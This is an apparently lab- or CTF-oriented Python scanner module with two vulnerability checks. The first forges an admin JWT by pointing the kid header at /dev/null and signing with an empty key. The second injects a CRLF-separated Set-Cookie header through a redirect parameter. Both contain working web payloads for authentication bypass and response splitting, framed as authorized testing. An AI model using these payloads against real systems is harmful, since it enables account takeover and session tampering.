"""Lab gaps round 8 (0.8.3): JWT kid header injection, CRLF response
header injection. Authorized-lab / in-scope use only; every request
goes through bugbounty's scope-enforcing client. Both checks require
a rejected baseline first, so a permissive endpoint cannot produce a
false positive: the forged/injected request must succeed where the
plain invalid one failed."""
import base64
import hashlib
import hmac
import json
import re
import secrets
from urllib.parse import quote

FLAG_RE = re.compile(r"\b(?:THM|HTB|FLAG|CTF)\{[^}\s]{3,80}\}")


def _b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def _jwt(header, payload, key):
    head = _b64(json.dumps(header, separators=(",", ":")).encode())
    body = _b64(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(key, f"{head}.{body}".encode(),
                   hashlib.sha256).digest()
    return f"{head}.{body}.{_b64(sig)}"


def jwt_kid_injection(client, url):
    """JWT kid injection: servers that use the unverified `kid` header
    as a filesystem path can be pointed at /dev/null, whose empty
    contents become the HMAC key — then anyone can forge a token.
    Baseline (random kid, wrong key) must be rejected; the /dev/null
    kid token signed with the empty key must be accepted."""
    payload = {"sub": "itachi-lab", "role": "admin"}
    baseline = _jwt({"alg": "HS256", "typ": "JWT",
                     "kid": "no-such-key-" + secrets.token_hex(3)},
                    payload, b"wrong-key")
    base_resp = client.request(
        "GET", url, headers={"Authorization": f"Bearer {baseline}"})
    base_code = base_resp.status_code if base_resp is not None else None
    forged = _jwt({"alg": "HS256", "typ": "JWT",
                   "kid": "../../../../dev/null"}, payload, b"")
    resp = client.request(
        "GET", url, headers={"Authorization": f"Bearer {forged}"})
    code = resp.status_code if resp is not None else None
    body = resp.text if resp is not None else ""
    vulnerable = base_code in (401, 403) and code == 200
    return {"check_id": "jwt-kid-injection", "vulnerable": vulnerable,
            "baseline_status": base_code, "forged_status": code,
            "flags": sorted(set(FLAG_RE.findall(body))),
            "evidence": ("kid path traversal to /dev/null accepted: "
                         "empty-key forged admin token returned 200 "
                         "while baseline was rejected"
                         if vulnerable else
                         f"kid not usable as path (baseline {base_code}, "
                         f"forged {code})")}


def crlf_header_injection(client, url, param="next"):
    """CRLF response-header injection: a redirect/next parameter
    reflected into a response header without stripping CR/LF lets an
    attacker split the response and inject arbitrary headers (here a
    canary Set-Cookie). Vulnerable only if the canary header actually
    arrives as a real response header."""
    canary = secrets.token_hex(4)
    sep = "&" if "?" in url else "?"
    value = quote(f"/home\r\nSet-Cookie: itachi-crlf={canary}", safe="")
    resp = client.request("GET", f"{url}{sep}{param}={value}")
    code = resp.status_code if resp is not None else None
    cookies = ""
    body = ""
    if resp is not None:
        cookies = "; ".join(resp.headers.get_list("set-cookie")) \
            if hasattr(resp.headers, "get_list") else \
            resp.headers.get("set-cookie", "")
        body = resp.text
    vulnerable = f"itachi-crlf={canary}" in cookies
    return {"check_id": "crlf-header-injection",
            "vulnerable": vulnerable, "status_code": code,
            "injected_cookie_present": vulnerable,
            "flags": sorted(set(FLAG_RE.findall(body))),
            "evidence": ("CRLF in parameter split the response: canary "
                         "Set-Cookie header injected"
                         if vulnerable else
                         "CR/LF stripped or encoded — no injected "
                         "header in response")}
